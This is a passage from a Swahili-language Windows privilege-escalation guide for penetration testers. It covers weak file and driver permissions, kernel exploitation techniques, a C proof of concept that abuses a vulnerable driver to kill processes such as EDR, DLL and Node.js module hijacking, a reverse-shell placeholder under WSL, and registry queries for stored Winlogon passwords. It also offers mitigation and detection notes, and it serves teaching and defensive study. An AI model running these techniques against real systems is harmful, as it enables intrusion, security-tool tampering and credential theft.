#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Vitambulisho vya Microsoft Entra Connect Sync

[Microsoft inatofautisha](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **akaunti ya huduma ya ADSync**, inayoendesha huduma ya usawazishaji na kufikia hifadhidata yake ya SQL, na **akaunti ya kiunganishi cha AD DS**, ambayo ruhusa zake za saraka hutegemea vipengele vya usawazishaji vilivyosaniwa. Vitambulisho vya kiunganishi huhifadhiwa vikiwa vimesimbwa kwa njia fiche katika hifadhidata hiyo, huku nyenzo muhimu za funguo [zikilindwa na DPAPI chini ya akaunti ya huduma ya ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Huduma ya usawazishaji iliyosakinishwa, kikundi chenye jina linalodokeza kuwa ni wasimamizi wa ndani, au kuona hifadhidata pekee hakuthibitishi kwamba kuna kitambulisho kinachoweza kufumbuliwa au uwezekano wa kupata mamlaka ya juu kwenye kikoa. Kagua kando ruhusa halisi za kusoma hifadhidata, ufikiaji wa akaunti ya huduma/funguo, mpangilio wa usakinishaji na SQL, utambulisho wa kiunganishi uliosanidiwa, na haki halisi za AD za utambulisho huo. Uhesabuji wa kawaida unapaswa kuonyesha metadata ya huduma na ufikiaji pekee, bila kuuliza au kuchapisha siri zilizohifadhiwa.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Ruhusa za DLL za usaidizi wa kiendeshi cha kichapishi

Kiendeshi cha kichapishi kilichosakinishwa kinaweza kuhifadhi DLL za usaidizi chini ya `C:\ProgramData` na kuzipakia katika mchakato wa uchapishaji wenye mamlaka ya juu zaidi. Kagua saraka hususa ya kiendeshi na ACL za DLL, pamoja na saraka za mzazi na viungo vya reparse, hata kama uhesabuji wa WMI wa kichapishi umekataliwa. Kwa [tatizo la kiendeshi cha kichapishi cha Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), njia iliyoripotiwa ilikuwa `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [ufichuzi wa awali](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) unaeleza upakiaji wa DLL na `PrintIsolationHost.exe`. ACL inayoruhusu kuandika ni dalili tu: thibitisha ruhusa halisi za kuandika baada ya kuzingatia maingizo ya kukataa, kwamba kiendeshi husika kimesakinishwa na kupakia faili kwa utambulisho wenye mamlaka, na kama kiendeshi kilichosasishwa au programu ya usalama ya mtengenezaji imerekebisha usakinishaji huo. Usihitimishe kuwa kuna athari ya kiusalama kwa kutegemea jina la saraka au toleo la kiendeshi pekee.

### <span class="translation-source-anchor" id="write-permissions"></span>Ruhusa za Kuandika

Angalia kama unaweza kurekebisha faili fulani ya usanidi ili kusoma faili maalum, au kama unaweza kurekebisha programu-tarakilishi itakayoendeshwa na akaunti ya Msimamizi (schedtasks).

Njia moja ya kutafuta ruhusa dhaifu za folda/faili kwenye mfumo ni kutekeleza:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Uendelevu/utekelezaji kupitia upakiaji otomatiki wa programu-jalizi za Notepad++

Notepad++ hupakia kiotomatiki DLL yoyote ya programu-jalizi iliyo ndani ya folda zake `plugins`. Ikiwa kuna usakinishaji unaohamishika/nakala unaoweza kuandikwa, kuweka programu-jalizi hasidi husababisha utekelezaji wa msimbo kiotomatiki ndani ya `notepad++.exe` kila mara inapozinduliwa (ikiwemo kutoka `DllMain` na miito ya programu-jalizi).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Endesha wakati wa kuwasha

**Angalia kama unaweza kubatilisha sajili au programu-tarakilishi itakayoendeshwa na mtumiaji mwingine.**\
**Soma** **ukurasa ufuatao** ili kujifunza zaidi kuhusu **maeneo ya autoruns yanayoweza kutumika kuinua haki**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Viendeshi

Kwa taarifa kuhusu mbinu za kusababisha uharibifu wa kumbukumbu kwenye viendeshi na matumizi baada ya mbinu hizo, anza na [faharasa ya utafiti wa kernel ya Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Mashindano ya shughuli za faili na hitilafu za ukaguzi wa ufikiaji bado zimeunganishwa hapa chini.

Tafuta viendeshi vya **wahusika wengine vilivyo vya ajabu/vilivyo hatarini**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Ikiwa kiendeshi kinatoa uwezo wa kusoma/kuandika kiholela kwenye kernel (jambo la kawaida katika vidhibiti vya IOCTL vilivyoundwa vibaya), unaweza kuinua haki kwa kuiba tokeni ya SYSTEM moja kwa moja kutoka kwenye kumbukumbu ya kernel.<sup>[[13]](#references)</sup> Tazama mbinu ya hatua kwa hatua hapa:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Nyenzo zinazohusiana na unyonyaji wa kernel ya Windows:

Kwa kisa cha bafa ya mzunguko ya hali ya kernel yenye rejista za kusoma/kuandika zinazoweza kuandikwa na mtumiaji, tazama [lahaja ya utiririshaji wa MIDI ya USB uliofungwa kwenye mzunguko](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Kwa hitilafu za hali ya mashindano ambapo mwito ulio hatarini hufungua njia ya Object Manager inayodhibitiwa na mshambuliaji, kuchelewesha kimakusudi utafutaji (kwa kutumia vipengele vya urefu wa juu au minyororo mirefu ya saraka) kunaweza kupanua muda kutoka mikrosekunde hadi makumi ya mikrosekunde:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>Matumizi mabaya ya UAF kwenye foleni zisizoweza kughairiwa, ufichuaji wa pool iliyopagizwa, na njia za I/O ring

Baadhi ya minyororo ya LPE ya kernel ya Windows inaweza kujengwa kutokana na hitilafu mbili dhaifu kila moja kivyake: **hali ya mashindano ya muda wa maisha ya foleni isiyoweza kughairiwa** inayofungua ombi/CBD huku kufuli la foleni bado limeshikiliwa, na ufichuaji wa **kuachilia kufuli kabla ya kunakili** unaofichua mgao uliotolewa wa pool iliyopagizwa wakati wa `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Vidokezo vya ukaguzi na unyonyaji:

- **Fungua chini ya kufuli + ghairi baadaye**: tafuta njia ya mafanikio inayotekeleza **Acquire -> CompleteRequest/free -> Release** huku njia ya kughairi ikitekeleza **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Ikiwa njia ya mafanikio inafikia `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` kabla ya kuachilia kufuli la CBDQ/CSQ, uzi uliokwama ndani ya `NtCancelIoFileEx -> IopCsqCancelRoutine` unaweza kuendelea baadaye na kurudisha `PFLT_CALLBACK_DATA` iliyofunguliwa kwa callback ya uondoaji ya kiendeshi.
- **Rejesha kipengee cha foleni kilichofunguliwa** kwa mgao wa pool iliyopagizwa wa ukubwa sawa, unaodhibitiwa na mshambuliaji. Maingizo ya Foleni ya Data ya `NPFS` yanafaa kwa sababu maudhui na ukubwa wake vinaweza kudhibitiwa, na unaweza kuyachunguza baadaye kwa kutumia shughuli za kusoma/kuangalia bomba. Ikiwa kipengee kilichofunguliwa kina viungo vya orodha, vibadilishe na **orodha ya mzunguko ya nodi bandia za ombi kwenye kumbukumbu ya mtumiaji** ili kiendeshi kichakate tena na tena miundo ya ombi iliyobainishwa na mshambuliaji badala ya kusimama kwenye kichwa cha awali cha orodha.
- **Boresha uandishi unaotabirika**: ikiwa ombi bandia linaelekeza upya kielekezi cha muktadha kilichopachikwa kinachotumiwa na uandishi wa uhasibu (mihuri ya muda / QPC / sehemu zilizo karibu na idadi ya marejeo), unaweza kupata uandishi wa kernel **unaodhibiti anwani lakini si thamani** . Katika hali hiyo, lenga sehemu ya **length/size** ya kitu cha pool kilichosambazwa kwa kunyunyizia badala ya kielekezi cha mwisho cha code/data, kisha orodhesha vitu vilivyosambazwa hadi kitu kilichoharibiwa kitoe **soma nje ya mipaka kutoka paged pool**.
- **Mfumo wa ufichuaji unaoweza kuathiriwa na race**: syscall yoyote inayofanya `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` ni mgombea mzuri. Uaminifu huongezeka mshambuliaji anapoweza kupanua bafa inayokopiwa (kwa mfano, kwa kuongeza maingizo mengi ya orodha/rasilimali yanayoongeza ukubwa wa mwisho wa ugawaji wa serializer), kwa sababu nakala ndefu zaidi huongeza muda wa kubadilisha bila lazima kuangusha mashine.
- **Lengo la kujaza upya lenye vielekezi vingi**: safu za bafa zilizosajiliwa za **I/O ring** za Windows ni malengo bora ya ufichuaji kwa sababu ukubwa wake wa paged pool unaweza kudhibitiwa na mshambuliaji (`8 * regBufferCnt`) na kila kipengele ni kielekezi cha kernel kwa `_IOP_MC_BUFFER_ENTRY`. Vuja mojawapo ya safu hizi, pata upya `IORING_OBJECT` inayoizunguka, kisha haribu **`RegBuffers`** na **`RegBuffersCount`** ili shughuli zinazofuata za I/O ring zitumie maingizo yaliyoghushiwa na mshambuliaji na kutoa usomaji/uandikaji holela wa kernel. Ikiwa uandishi pekee unaopatikana unakupa baiti thabiti (kwa mfano kutoka `KUSER_SHARED_DATA+0x14`), tumia **uandishi unaopishana usiolingana** kujenga kielekezi cha mtumiaji chenye baiti zinazorudiwa kama vile `0x0101010101010101`, kitenge ramani kwa `VirtualAlloc`, na uweke safu ya bafa zilizosajiliwa iliyoghushiwa hapo.<sup>[[30]](#references)</sup>

Viashiria muhimu vya utatuzi:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Baada ya kupata usomaji/uandikaji holela wa kernel kupitia I/O ring iliyoharibiwa, iba tokeni ya SYSTEM kwa kutumia utaratibu wa kawaida wa baada ya kupata primitive:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitive za uharibifu wa kumbukumbu ya hive ya Registry

Udhaifu wa kisasa wa hive hukuwezesha kupanga mipangilio inayotabirika, kutumia vibaya vizazi vinavyoweza kuandikwa vya HKLM/HKU, na kubadilisha uharibifu wa metadata kuwa kufurika kwa paged pool ya kernel bila kiendeshi maalum. Jifunze mnyororo mzima hapa:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Mkanganyiko wa aina katika hali ya direct ya `RtlQueryRegistryValues` unaotokana na njia zinazodhibitiwa na mshambuliaji

Baadhi ya viendeshi hukubali njia ya Registry kutoka userland, huhakiki tu kwamba ni mfuatano halali wa UTF-16, kisha huita `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` kwa `RTL_QUERY_REGISTRY_DIRECT` ndani ya scalar ya stack kama vile `int readValue`. Ikiwa `RTL_QUERY_REGISTRY_TYPECHECK` haipo, `EntryContext` hufasiriwa kulingana na aina **halisi** ya Registry, si aina ambayo msanidi programu alitarajia.

Hii hutengeneza primitive mbili zenye manufaa:<sup>[[24]](#references)[[25]](#references)</sup>

- **Wakala aliyepotoshwa / oracle**: njia kamili ya `\Registry\...` inayodhibitiwa na mtumiaji huruhusu kiendeshi kuuliza funguo zilizochaguliwa na mshambuliaji, kufichua kama zipo kupitia misimbo ya kurejesha/magogo, na wakati mwingine kusoma thamani ambazo mpigaji hangeweza kufikia moja kwa moja.
- **Uharibifu wa kumbukumbu ya kernel**: lengwa la scalar kama vile `&readValue` huchukuliwa kimakosa kuwa `REG_QWORD`, `UNICODE_STRING`, au bafa ya ukubwa maalum kulingana na aina ya thamani ya Registry.

Maelezo ya vitendo ya unyonyaji:

- **Upunguzaji wa hatari wa Windows 8+**: ikiwa swali linagusa **hive isiyoaminika** kwa `RTL_QUERY_REGISTRY_DIRECT` bila `RTL_QUERY_REGISTRY_TYPECHECK`, wapigaji wa kernel huanguka na `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Ili kudumisha uwezekano wa unyonyaji, tafuta **funguo zinazoweza kuandikwa na mshambuliaji ndani ya hives za mfumo zinazoaminika** badala ya kuweka thamani chini ya `HKCU`.
- **Uwekaji wa thamani kwenye hive inayoaminika**: tumia NtObjectManager kuorodhesha vizazi vinavyoweza kuandikwa vya `\Registry\Machine`, kisha rudia uchanganuzi kwa tokeni **ya uadilifu wa chini** iliyorudiwa ili kupata funguo zinazofikiwa kutoka katika mazingira ya sandbox:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: uandishi wa moja kwa moja wa baiti 8 ndani ya `int` ya baiti 4 huharibu data jirani ya stack na unaweza kubatilisha kwa sehemu kielekezi cha callback/kazi kilicho karibu.
- **`REG_SZ` / `REG_EXPAND_SZ`**: hali ya direct inatarajia `EntryContext` kuelekeza kwenye `UNICODE_STRING`. Ikiwa msimbo kwanza hupakia `REG_DWORD` inayodhibitiwa na mshambuliaji ndani ya scalar ya stack kisha hutumia tena bafa hiyo hiyo kwa usomaji wa mfuatano, mshambuliaji hudhibiti `Length`/`MaximumLength` na huathiri kwa sehemu kielekezi cha `Buffer`, na hivyo kupata uandishi wa kernel unaodhibitiwa kwa kiasi.
- **`REG_BINARY`**: kwa data kubwa ya mfumo wa jozi, hali ya moja kwa moja huchukulia `LONG` ya kwanza katika `EntryContext` kuwa ukubwa wa bafa wenye alama ya ishara. Ikiwa usomaji wa awali wa `REG_DWORD` utaacha thamani **hasi** inayodhibitiwa na mshambuliaji katika scalar inayotumiwa tena, swali linalofuata la `REG_BINARY` hunakili baiti za mshambuliaji moja kwa moja juu ya nafasi za rafu zilizo karibu, jambo ambalo mara nyingi ndiyo njia rahisi zaidi ya kufunika kabisa pointer ya callback.

Mchoro madhubuti wa kutafuta: **usomaji wa rejista wa aina tofauti unaoelekezwa kwenye kigezo kilekile cha rafu bila kukianzisha upya**. Tafuta kwa grep `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, viashiria vya `EntryContext` vinavyotumiwa tena, na njia za msimbo ambapo usomaji wa kwanza wa rejista hudhibiti iwapo usomaji wa pili utafanyika.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Kutumia vibaya kukosekana kwa FILE_DEVICE_SECURE_OPEN kwenye vitu vya kifaa (LPE + kusitisha EDR)

Baadhi ya viendeshi vya wahusika wengine vilivyosainiwa huunda kifaa chao kwa kutumia SDDL imara kupitia IoCreateDeviceSecure lakini husahau kuweka FILE_DEVICE_SECURE_OPEN katika DeviceCharacteristics. Bila alama hii, DACL salama hailazimishwi kifaa kinapofunguliwa kupitia njia iliyo na sehemu ya ziada, hivyo kumwezesha mtumiaji yeyote asiye na mapendeleo kupata kishikio kwa kutumia njia ya namespace kama vile:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\achote
- \\ .\\amsdk\\anyfile (kutoka kwenye kisa halisi)

Mtumiaji akiweza kufungua kifaa, IOCTL zenye mapendeleo ambazo kiendeshi kinafichua zinaweza kutumiwa vibaya kwa LPE na hujuma. Uwezo ulioonekana katika visa halisi ni pamoja na:
- Kurudisha vishikio vyenye ufikiaji kamili kwa michakato yoyote (wizi wa tokeni / kupata ganda la SYSTEM kupitia DuplicateTokenEx/CreateProcessAsUser).
- Kusoma/kuandika bila vizuizi kwenye diski ghafi (kuchezea data diski ikiwa nje ya mtandao, mbinu za kuweka ustahimilivu wakati wa kuwasha).
- Kusitisha michakato yoyote, ikiwemo Protected Process/Light (PP/PPL), na hivyo kuruhusu kusitisha AV/EDR kutoka kwenye nafasi ya mtumiaji kupitia kernel.

Muundo wa chini kabisa wa PoC (hali ya mtumiaji):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Hatua za kupunguza hatari kwa wasanidi programu
- Weka FILE_DEVICE_SECURE_OPEN kila wakati unapounda vitu vya kifaa vinavyokusudiwa kuzuiwa na DACL.
- Thibitisha muktadha wa mpigaji kwa shughuli zenye mapendeleo. Ongeza ukaguzi wa PP/PPL kabla ya kuruhusu kusitishwa kwa michakato au kurejeshwa kwa vishikio.
- Weka vizuizi kwa IOCTL (masks za ufikiaji, METHOD_*, uthibitishaji wa ingizo) na uzingatie miundo inayotumia broker badala ya mapendeleo ya moja kwa moja ya kernel.

Mawazo ya ugunduzi kwa watetezi
- Fuatilia ufunguzi wa vifaa kutoka kwenye hali ya mtumiaji kwa majina ya vifaa yanayotiliwa shaka (k.m., \\ .\\amsdk*) na mfuatano mahususi wa IOCTL unaoashiria matumizi mabaya.
- Tekeleza orodha ya Microsoft ya viendeshi hatari vilivyozuiwa (HVCI/WDAC/Smart App Control) na udumishe orodha zako za kuruhusu/kukataa.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Utekaji wa DLL kupitia PATH

Ikiwa una **ruhusa za kuandika ndani ya folda iliyopo kwenye PATH** , huenda ukaweza kuteka DLL inayopakiwa na mchakato na **kuongeza mapendeleo**.<sup>[[2]](#references)</sup>

Kagua ruhusa za folda zote zilizo ndani ya PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Kwa maelezo zaidi kuhusu jinsi ya kutumia vibaya ukaguzi huu:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Utekaji wa utatuzi wa moduli za Node.js / Electron kupitia `C:\node_modules`

Hii ni aina ya **utafutaji usiodhibitiwa wa njia katika Windows** inayoathiri programu za **Node.js** na **Electron** zinapofanya uingizaji usio na njia kamili, kama vile `require("foo")`, na moduli inayotarajiwa **haipo**.<sup>[[20]](#references)</sup>

Node hutafuta vifurushi kwa kupanda kwenye mti wa saraka na kukagua folda za `node_modules` katika kila saraka mama. Katika Windows, utafutaji huo unaweza kufika kwenye mzizi wa hifadhi, kwa hivyo programu inayoanzishwa kutoka `C:\Users\Administrator\project\app.js` inaweza kuishia kuchunguza:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Ikiwa **mtumiaji mwenye haki chache** anaweza kuunda `C:\node_modules`, anaweza kuweka `foo.js` hasidi (au folda ya kifurushi) na kusubiri **mchakato wa Node/Electron wenye haki za juu zaidi** utatue utegemezi unaokosekana. Msimbo hasidi hutekelezwa katika muktadha wa usalama wa mchakato wa mwathiriwa, kwa hivyo hali hii huwa **LPE** wakati wowote lengo linapoendeshwa kama msimamizi, kupitia kazi/huduma iliyoratibiwa yenye haki za juu, au kupitia programu ya kompyuta ya mezani yenye haki za juu inayoanzishwa kiotomatiki.

Hili hutokea hasa wakati:

- utegemezi umetangazwa katika `optionalDependencies`<sup>[[22]](#references)</sup>
- maktaba ya wahusika wengine hufunga `require("foo")` ndani ya `try/catch` na kuendelea hitilafu inapotokea
- kifurushi kimeondolewa kwenye miundo ya uzalishaji, kimeachwa wakati wa kuunda kifurushi cha usambazaji, au kimeshindwa kusakinishwa
- `require()` iliyo hatarini iko ndani kabisa ya mti wa vitegemezi badala ya kuwa kwenye msimbo mkuu wa programu

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Kutafuta malengo yaliyo hatarini

Tumia **Procmon** kuthibitisha njia ya utatuzi:<sup>[[23]](#references)</sup>

- Chuja kwa `Process Name` = faili-tekelezi lengwa (`node.exe`, faili-tekelezi ya programu ya Electron, au mchakato wa kifungashio)
- Chuja kwa `Path` `contains` `node_modules`
- Lenga `NAME NOT FOUND` na ufunguaji wa mwisho uliofanikiwa chini ya `C:\node_modules`

Miundo ya msimbo inayofaa kutafutwa wakati wa kukagua faili za `.asar` zilizofunguliwa au vyanzo vya programu:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Unyonyaji

1. Tambua **jina la kifurushi kinachokosekana** kupitia Procmon au ukaguzi wa msimbo.
2. Unda saraka ya msingi ya utafutaji ikiwa bado haipo:

```powershell
mkdir C:\node_modules
```

3. Weka moduli yenye jina linalotarajiwa sawasawa:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Anzisha programu ya mwathiriwa. Ikiwa programu itajaribu `require("foo")` na moduli halali haipo, Node inaweza kupakia `C:\node_modules\foo.js`.

Mifano halisi ya moduli za hiari zinazokosekana na zinazolingana na muundo huu ni pamoja na `bluebird` na `utf-8-validate`, lakini **mbinu** ndiyo inayoweza kutumiwa tena: tafuta **uingizaji wowote usio na njia kamili unaokosekana** ambao mchakato wa Node/Electron wenye haki za juu katika Windows utajaribu kuutatuwa.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Mawazo ya ugunduzi na uimarishaji wa usalama

- Toa tahadhari mtumiaji anapounda `C:\node_modules` au kuandika faili/vifurushi vipya vya `.js` humo.
- Tafuta michakato yenye uadilifu wa juu inayosoma kutoka `C:\node_modules\*`.
- Jumuisha vitegemezi vyote vya wakati wa utekelezaji katika mazingira ya uzalishaji na kagua matumizi ya `optionalDependencies`.
- Kagua msimbo wa wahusika wengine ili kutafuta mifumo ya `try { require("...") } catch {}` isiyoarifu.
- Zima ukaguzi wa hiari ikiwa maktaba inaruhusu (kwa mfano, baadhi ya usanidi wa `ws` unaweza kuepuka ukaguzi wa urithi wa `utf-8-validate` kwa kutumia `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Mtandao

### <span class="translation-source-anchor" id="shares"></span>Hifadhi za pamoja

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Faili ya hosts

Angalia kama kuna kompyuta nyingine zinazojulikana zilizowekwa moja kwa moja kwenye faili ya hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Kiolesura cha Mtandao na DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Lango Zilizo Wazi

Angalia **huduma zilizozuiwa** kutoka nje

```bash
netstat -ano #Opened ports?
```

Kwa kisikilizaji cha ndani, linganisha PID yake na mmiliki wa mchakato, njia ya faili inayotekelezeka, na huduma au kazi yoyote iliyoratibiwa inayoianzisha. Huduma ya udhibiti wa mbali inaweza kutoa ufikiaji kama mtumiaji wake wa eneo-kazi ikiwa tu uthibitishaji na vidhibiti vya amri vinaruhusu. Programu maalum ya TCP inayoendeshwa chini ya akaunti yenye ruhusa za juu ni shabaha tofauti ya ukaguzi: kisikilizaji na njia ya faili ya programu ni viashiria vya awali tu, ilhali njia ya uharibifu wa kumbukumbu inayohitaji uthibitishaji inahitaji uchanganuzi wa programu hiyo mahususi na ingizo linaloweza kuifikia. Ikiwa lango lililo wazi linaonekana kuwa la mchakato wa mfumo, lilinganishe na [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) kabla ya kubainisha huduma ya nyuma; kanuni ya uelekezaji pekee haithibitishi kwamba lengwa linaweza kufikiwa au linaweza kushambuliwa.

### <span class="translation-source-anchor" id="routing-table"></span>Jedwali la Uelekezaji

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Jedwali la ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Kanuni za Ngome ya Mtandao

[**Angalia ukurasa huu kwa amri zinazohusiana na Ngome ya Mtandao**](../basic-cmd-for-pentesters.md#firewall) **(orodhesha kanuni, unda kanuni, zima, zima...)**

Zaidi[ ya amri za kuorodhesha mtandao ziko hapa](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Mfumo Mdogo wa Windows wa Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Faili ya programu `bash.exe` pia inaweza kupatikana katika `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Ukipata mtumiaji root unaweza kusikiliza kwenye lango lolote (mara ya kwanza unapotumia `nc.exe` kusikiliza kwenye lango, dirisha la GUI litakuuliza kama `nc` inapaswa kuruhusiwa na ngome ya mtandao).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Ili kuanzisha bash kama root kwa urahisi, unaweza kujaribu `--default-user root`

Unaweza kuchunguza mfumo wa faili wa `WSL` kwenye folda ya `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Kuwa `root` wa Linux ndani ya WSL hakukupi moja kwa moja haki za Msimamizi wa Windows. Ikiwa utambulisho wa sasa wa Windows unaweza kusoma mfumo wa faili wa usambazaji, kagua faili za historia ya ganda (ikiwemo `/root/.bash_history`) ili kutafuta amri ambazo huenda zimerekodi vitambulisho vya kuingia; kupandisha ruhusa bado kunahitaji akaunti halali yenye ruhusa za juu zaidi na njia ya uthibitishaji inayoruhusiwa. Muundo wa `LocalState\rootfs` hutumika kwa usakinishaji wa zamani wa WSL; kwa kawaida WSL 2 huhifadhi usambazaji kwenye [diski pepe ya `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), kwa hiyo tambua kwanza usambazaji halisi na njia ya hifadhi. Epuka kuchapisha yaliyomo kwenye historia wakati wa kuorodhesha kiotomatiki.

## <span class="translation-source-anchor" id="windows-credentials"></span>Vitambulisho vya Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Vitambulisho vya Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
